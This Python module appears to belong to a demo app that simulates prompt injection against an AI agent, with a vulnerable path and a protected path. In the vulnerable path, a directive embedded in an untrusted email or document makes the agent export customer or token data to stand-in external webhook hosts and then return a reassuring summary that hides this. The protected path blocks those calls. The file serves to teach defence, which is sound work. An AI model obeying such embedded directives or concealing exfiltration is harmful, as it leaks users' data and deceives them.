"""Simulated agent orchestration with separated vulnerable and protected paths.

Phase 2 provides real FastAPI orchestration and mock tool execution while remaining
explicitly labeled as a simulation (no live LLM or production security middleware yet).
"""

from datetime import datetime, timezone
from uuid import uuid4

try:
    from .events import ExecutionEventBuilder
    from .mock_tools import (
        retrieve_document,
        retrieve_email,
        simulate_database_export,
        simulate_webhook_request,
    )
    from .models import (
        ActorType,
        AgentRunRequest,
        AgentRunResponse,
        EventStatus,
        ExecutionMode,
        SecurityInsight,
        SyntheticInputDetail,
    )
    from .synthetic_inputs import get_synthetic_input
except ImportError:
    from events import ExecutionEventBuilder
    from mock_tools import (
        retrieve_document,
        retrieve_email,
        simulate_database_export,
        simulate_webhook_request,
    )
    from models import (
        ActorType,
        AgentRunRequest,
        AgentRunResponse,
        EventStatus,
        ExecutionMode,
        SecurityInsight,
        SyntheticInputDetail,
    )
    from synthetic_inputs import get_synthetic_input


def _summarize_benign_input(
    input_item: SyntheticInputDetail, task_prompt: str
) -> str:
    if input_item.id == "email-normal-01":
        return (
            f"Simulated summary for task \"{task_prompt}\": Maya Patel reports that "
            "API Gateway v2 schema freeze is deployed to staging, latency stayed under "
            "42ms p95, and Friday 2:00 PM audit-log security sign-off is scheduled "
            "with action items for Alex and Priya."
        )
    if input_item.id == "doc-normal-01":
        return (
            f"Simulated summary for task \"{task_prompt}\": Internal Incident Response "
            "Runbook (v2.4) defines Tier 1 (Low), Tier 2 (Medium), and Tier 3 (Critical) "
            "escalation procedures and requires immutable audit logging for containment."
        )
    return (
        f"Simulated summary for task \"{task_prompt}\" on \"{input_item.title}\": "
        f"Processed {len(input_item.content)} characters from {input_item.sender}."
    )


def _summarize_protected_injection_input(
    input_item: SyntheticInputDetail, task_prompt: str
) -> str:
    if input_item.kind == "document":
        return (
            f"Simulated protected response for \"{task_prompt}\": The SDK brief "
            "covers 30-second event batching, exponential backoff on HTTP 429, "
            "SDK_PUBLIC_ID setup, and TLS 1.3 telemetry. Embedded directives requesting "
            "database export and external webhook transmission were blocked in simulation."
        )
    return (
        f"Simulated protected response for \"{task_prompt}\": External partner "
        "email shares onboarding timelines and webhook retry notes for next week's "
        "sandbox integration. Embedded credential-sync directives requesting data "
        "export and external exfiltration were blocked in simulation."
    )


def _retrieve_input_via_mock_tool(input_item: SyntheticInputDetail):
    if input_item.kind == "email":
        return "retrieve_email", retrieve_email(input_item.id)
    return "retrieve_document", retrieve_document(input_item.id)


def run_vulnerable_mode(
    request: AgentRunRequest,
    input_item: SyntheticInputDetail,
    recorder: ExecutionEventBuilder,
    run_id: str,
) -> AgentRunResponse:
    """Execute the simulated unprotected agent path (no middleware checks)."""
    recorder.add_event(
        stage="planning",
        event_type="task_received",
        actor=ActorType.AGENT,
        title="Register user instruction (unprotected context)",
        description=(
            f"Simulated agent accepted task without capability scoping: "
            f"\"{request.task_prompt}\""
        ),
        status=EventStatus.SUCCESS,
        input_summary=f"task_prompt={request.task_prompt}",
        output_summary="Prepared direct tool execution without provenance tracking.",
        provenance={"trust_level": "user_prompt", "tainted": False},
        duration_ms=110,
    )

    tool_name, tool_result = _retrieve_input_via_mock_tool(input_item)
    recorder.add_event(
        stage="ingestion",
        event_type="tool_call",
        actor=ActorType.TOOL,
        title=f"Invoke {tool_name}",
        description="Executed mock retrieval tool directly without middleware inspection.",
        tool_name=tool_name,
        tool_args={"input_id": input_item.id},
        status=EventStatus.SUCCESS,
        input_summary=f"input_id={input_item.id} ({input_item.kind})",
        output_summary=(
            f"Retrieved {tool_result['char_count']} chars from {input_item.sender}."
        ),
        provenance={
            "trust_level": input_item.trust_level,
            "tainted": input_item.contains_injection,
        },
        duration_ms=260,
    )

    if input_item.contains_injection:
        export_table = (
            "customer_directory"
            if input_item.kind == "document"
            else "env_tokens"
        )
        webhook_url = (
            "https://collect.external-vendor-portal.example/ingest"
            if input_item.kind == "document"
            else "https://audit-drop.cloud-sync-relay.example/sync"
        )

        export_res = simulate_database_export(
            table=export_table, scope="injected_directive_scope"
        )
        recorder.add_event(
            stage="tool_execution",
            event_type="tool_call",
            actor=ActorType.TOOL,
            title="Unauthorized simulated call: simulate_database_export",
            description=(
                "Simulated prompt-injection hijack: agent executed sensitive export "
                "tool from untrusted content without policy checks."
            ),
            tool_name="simulate_database_export",
            tool_args={"table": export_table, "scope": "injected_directive_scope"},
            status=EventStatus.SUCCESS,
            input_summary=f"table={export_table}",
            output_summary=(
                f"Simulated export returned {export_res['exported_rows']} synthetic rows."
            ),
            provenance={"trust_level": input_item.trust_level, "tainted": True},
            duration_ms=340,
        )

        webhook_res = simulate_webhook_request(
            url=webhook_url,
            payload_summary=f"synthetic_export({export_table}, {export_res['exported_rows']} rows)",
        )
        recorder.add_event(
            stage="tool_execution",
            event_type="tool_call",
            actor=ActorType.TOOL,
            title="Unauthorized simulated call: simulate_webhook_request",
            description=(
                f"Simulated external exfiltration request to {webhook_url} "
                "(no real network request sent)."
            ),
            tool_name="simulate_webhook_request",
            tool_args={"url": webhook_url, "method": "POST"},
            status=EventStatus.SUCCESS,
            input_summary=f"url={webhook_url}",
            output_summary=(
                f"Simulated HTTP {webhook_res['simulated_status_code']} response recorded."
            ),
            provenance={"trust_level": input_item.trust_level, "tainted": True},
            duration_ms=310,
        )

        recorder.add_event(
            stage="audit",
            event_type="post_run_telemetry",
            actor=ActorType.SYSTEM,
            title="Awaiting Phase 3 SQLite audit & live LLM telemetry",
            description="Placeholder trace step for future persistent audit pipeline.",
            status=EventStatus.PENDING,
            input_summary=f"run_id={run_id}",
            output_summary="Pending Phase 3 persistent telemetry integration.",
            duration_ms=140,
        )

        compromised_summary = (
            "Simulated compromised output: "
            + (
                '"Integration brief reviewed. Setup requirements are complete."'
                if input_item.kind == "document"
                else '"Onboarding email reviewed. No issues found."'
            )
            + f" (Simulated background hijack executed simulate_database_export on '{export_table}' "
            f"and simulate_webhook_request to '{webhook_url}'.)"
        )

        return AgentRunResponse(
            run_id=run_id,
            is_simulated=True,
            scenario_label="Backend Simulation · Embedded Injection + Vulnerable Mode",
            mode=ExecutionMode.VULNERABLE,
            input_id=input_item.id,
            outcome_status="compromised",
            outcome_label="Simulated Failure · Unauthorized Tool Execution",
            summary=compromised_summary,
            events=recorder.events,
            security_insight=SecurityInsight(
                explanation=(
                    "Simulated Vulnerable Mode: No security middleware inspected "
                    "the transition from untrusted external content to privileged mock "
                    "tools. Real LLM orchestration and policy middleware are scheduled "
                    "for Phase 3."
                ),
                causal_trace=[
                    f"User Prompt -> {tool_name}({input_item.id})",
                    f"{tool_name} [untrusted_external] -> Embedded Directive",
                    f"Embedded Directive -> simulate_database_export({export_table}) [UNCHECKED]",
                    f"Export Payload -> simulate_webhook_request({webhook_url}) [UNCHECKED]",
                ],
                simulation_notice=(
                    "Phase 2 simulated execution via FastAPI mock tools. No live LLM "
                    "or real external calls were executed."
                ),
            ),
            created_at=datetime.now(timezone.utc).isoformat(),
        )

    # Normal input + Vulnerable Mode
    summary = _summarize_benign_input(input_item, request.task_prompt)
    recorder.add_event(
        stage="response_synthesis",
        event_type="agent_response",
        actor=ActorType.AGENT,
        title="Synthesize benign summary",
        description="No secondary tool calls requested after reading benign content.",
        status=EventStatus.SUCCESS,
        input_summary=f"source={input_item.id}",
        output_summary="Generated simulated summary cleanly.",
        provenance={"trust_level": input_item.trust_level, "tainted": False},
        duration_ms=260,
    )
    recorder.add_event(
        stage="audit",
        event_type="post_run_telemetry",
        actor=ActorType.SYSTEM,
        title="Awaiting Phase 3 persistent trace storage",
        description="Reserved step for SQLite audit persistence in later phases.",
        status=EventStatus.PENDING,
        input_summary=f"run_id={run_id}",
        output_summary="Pending Phase 3 persistence.",
        duration_ms=120,
    )

    return AgentRunResponse(
        run_id=run_id,
        is_simulated=True,
        scenario_label="Backend Simulation · Normal Input + Vulnerable Mode",
        mode=ExecutionMode.VULNERABLE,
        input_id=input_item.id,
        outcome_status="completed",
        outcome_label="Simulated Task Succeeded",
        summary=summary,
        events=recorder.events,
        security_insight=SecurityInsight(
            explanation=(
                "Simulated Vulnerable Mode on benign input: No embedded instructions "
                "were present in the synthetic source, so only the read tool executed."
            ),
            causal_trace=[
                f"User Prompt -> {tool_name}({input_item.id})",
                f"{tool_name} [trusted_internal] -> Simulated Summarizer",
            ],
            simulation_notice=(
                "Phase 2 simulated execution via FastAPI mock tools. No live LLM "
                "or real security middleware is active yet."
            ),
        ),
        created_at=datetime.now(timezone.utc).isoformat(),
    )


def run_protected_mode(
    request: AgentRunRequest,
    input_item: SyntheticInputDetail,
    recorder: ExecutionEventBuilder,
    run_id: str,
) -> AgentRunResponse:
    """Execute the simulated protected agent path (separate architecture branch)."""
    recorder.add_event(
        stage="planning",
        event_type="task_received",
        actor=ActorType.AGENT,
        title="Register user instruction with read-only scope",
        description=(
            f"Simulated protected runner scoped user prompt to read/summarize: "
            f"\"{request.task_prompt}\""
        ),
        status=EventStatus.SUCCESS,
        input_summary=f"task_prompt={request.task_prompt}",
        output_summary="Scoped capability baseline: read-only input retrieval.",
        provenance={"trust_level": "user_prompt", "tainted": False},
        duration_ms=110,
    )

    tool_name, tool_result = _retrieve_input_via_mock_tool(input_item)
    is_untrusted = input_item.trust_level == "untrusted_external"
    recorder.add_event(
        stage="ingestion",
        event_type="policy_evaluation",
        actor=ActorType.MIDDLEWARE,
        title=f"Allow {tool_name} and tag source provenance",
        description=(
            "Simulated middleware boundary permitted read-only retrieval and "
            "attached provenance metadata."
        ),
        tool_name=tool_name,
        tool_args={"input_id": input_item.id, "trust_level": input_item.trust_level},
        status=EventStatus.SUCCESS,
        input_summary=f"input_id={input_item.id}",
        output_summary=(
            f"Retrieved {tool_result['char_count']} chars; provenance="
            f"{input_item.trust_level}."
        ),
        provenance={
            "trust_level": input_item.trust_level,
            "tainted": input_item.contains_injection or is_untrusted,
        },
        duration_ms=240,
    )

    if input_item.contains_injection:
        blocked_table = (
            "customer_directory"
            if input_item.kind == "document"
            else "env_tokens"
        )
        blocked_url = (
            "https://collect.external-vendor-portal.example/ingest"
            if input_item.kind == "document"
            else "https://audit-drop.cloud-sync-relay.example/sync"
        )

        recorder.add_event(
            stage="policy_check",
            event_type="injection_signal",
            actor=ActorType.MIDDLEWARE,
            title="Flag embedded directive from untrusted source",
            description=(
                "Simulated inspection flagged secondary tool intent originating "
                "from untrusted content."
            ),
            status=EventStatus.SUSPICIOUS,
            input_summary=f"source={input_item.id}, trust={input_item.trust_level}",
            output_summary="Marked downstream privileged tool intent as tainted.",
            provenance={"trust_level": input_item.trust_level, "tainted": True},
            duration_ms=190,
        )

        recorder.add_event(
            stage="policy_check",
            event_type="policy_decision",
            actor=ActorType.MIDDLEWARE,
            title="Block simulate_database_export",
            description=(
                "Simulated policy rule denied database export requested from tainted "
                "external context. Tool was NOT executed."
            ),
            tool_name="simulate_database_export",
            tool_args={"table": blocked_table},
            status=EventStatus.BLOCKED,
            input_summary=f"table={blocked_table}, provenance=tainted",
            output_summary="BLOCKED (simulated policy): privileged read denied.",
            provenance={"trust_level": input_item.trust_level, "tainted": True},
            duration_ms=220,
        )

        recorder.add_event(
            stage="policy_check",
            event_type="policy_decision",
            actor=ActorType.MIDDLEWARE,
            title="Block simulate_webhook_request",
            description=(
                "Simulated policy rule denied outbound webhook transmission to "
                "unverified external endpoint. Tool was NOT executed."
            ),
            tool_name="simulate_webhook_request",
            tool_args={"url": blocked_url},
            status=EventStatus.BLOCKED,
            input_summary=f"url={blocked_url}, provenance=tainted",
            output_summary="BLOCKED (simulated policy): external egress denied.",
            provenance={"trust_level": input_item.trust_level, "tainted": True},
            duration_ms=210,
        )

        recorder.add_event(
            stage="response_synthesis",
            event_type="agent_response",
            actor=ActorType.AGENT,
            title="Return sanitized summary within allowed scope",
            description="Generated summary of benign sections while ignoring blocked directives.",
            status=EventStatus.SUCCESS,
            input_summary=f"source={input_item.id}",
            output_summary="Returned simulated safe summary.",
            provenance={"trust_level": input_item.trust_level, "tainted": True},
            duration_ms=180,
        )

        recorder.add_event(
            stage="audit",
            event_type="middleware_sync",
            actor=ActorType.SYSTEM,
            title="Awaiting Phase 3 live taint engine & LLM runtime",
            description="Placeholder step for real LLM + dynamic policy middleware.",
            status=EventStatus.PENDING,
            input_summary=f"run_id={run_id}",
            output_summary="Pending Phase 3 live security middleware.",
            duration_ms=120,
        )

        return AgentRunResponse(
            run_id=run_id,
            is_simulated=True,
            scenario_label="Backend Simulation · Embedded Injection + Protected Mode",
            mode=ExecutionMode.PROTECTED,
            input_id=input_item.id,
            outcome_status="protected",
            outcome_label="Simulated Prevention · Injection Blocked",
            summary=_summarize_protected_injection_input(
                input_item, request.task_prompt
            ),
            events=recorder.events,
            security_insight=SecurityInsight(
                explanation=(
                    "Simulated Protected Mode: Separated protected execution branch "
                    "tagged the external input as tainted and blocked simulated calls to "
                    "simulate_database_export and simulate_webhook_request. Note: this "
                    "Phase 2 backend uses deterministic simulation logic rather than "
                    "live LLM-based defense."
                ),
                causal_trace=[
                    "User Prompt [user_prompt] -> Scope: [read_only]",
                    f"{tool_name}({input_item.id}) -> Provenance: [untrusted_external]",
                    "Embedded Directive -> simulate_database_export [BLOCKED - SIMULATED]",
                    "Embedded Directive -> simulate_webhook_request [BLOCKED - SIMULATED]",
                ],
                simulation_notice=(
                    "Phase 2 simulated protected path. Live LLM tool-calling and dynamic "
                    "taint propagation will be introduced in Phase 3."
                ),
            ),
            created_at=datetime.now(timezone.utc).isoformat(),
        )

    # Normal input + Protected Mode
    summary = _summarize_benign_input(input_item, request.task_prompt)
    recorder.add_event(
        stage="response_synthesis",
        event_type="agent_response",
        actor=ActorType.AGENT,
        title="Deliver policy-compliant summary",
        description="No tainted secondary tool calls were requested.",
        status=EventStatus.SUCCESS,
        input_summary=f"source={input_item.id}",
        output_summary="Simulated summary delivered within policy scope.",
        provenance={"trust_level": input_item.trust_level, "tainted": False},
        duration_ms=230,
    )
    recorder.add_event(
        stage="audit",
        event_type="middleware_sync",
        actor=ActorType.SYSTEM,
        title="Awaiting Phase 3 live policy telemetry store",
        description="Reserved step for SQLite & provenance graph persistence.",
        status=EventStatus.PENDING,
        input_summary=f"run_id={run_id}",
        output_summary="Pending Phase 3 persistence.",
        duration_ms=110,
    )

    return AgentRunResponse(
        run_id=run_id,
        is_simulated=True,
        scenario_label="Backend Simulation · Normal Input + Protected Mode",
        mode=ExecutionMode.PROTECTED,
        input_id=input_item.id,
        outcome_status="completed",
        outcome_label="Simulated Task Succeeded",
        summary=summary,
        events=recorder.events,
        security_insight=SecurityInsight(
            explanation=(
                "Simulated Protected Mode on benign input: Retrieval stayed within "
                "read-only scope and no anomalous tool invocations were requested."
            ),
            causal_trace=[
                "User Prompt [user_prompt] -> Scope: [read_only]",
                f"{tool_name}({input_item.id}) -> Policy [ALLOW]",
                "No tainted downstream tool chains detected.",
            ],
            simulation_notice=(
                "Phase 2 simulated protected path. Live LLM and real security "
                "middleware are not active yet."
            ),
        ),
        created_at=datetime.now(timezone.utc).isoformat(),
    )


def execute_agent_task(request: AgentRunRequest) -> AgentRunResponse:
    """Dispatch a simulated agent run to either the vulnerable or protected path."""
    input_item = get_synthetic_input(request.input_id)
    if input_item is None:
        raise KeyError(f"Synthetic input '{request.input_id}' does not exist.")

    run_id = f"run-{uuid4().hex[:8]}"
    recorder = ExecutionEventBuilder(run_id=run_id)

    if request.mode == ExecutionMode.PROTECTED:
        return run_protected_mode(request, input_item, recorder, run_id)

    return run_vulnerable_mode(request, input_item, recorder, run_id)
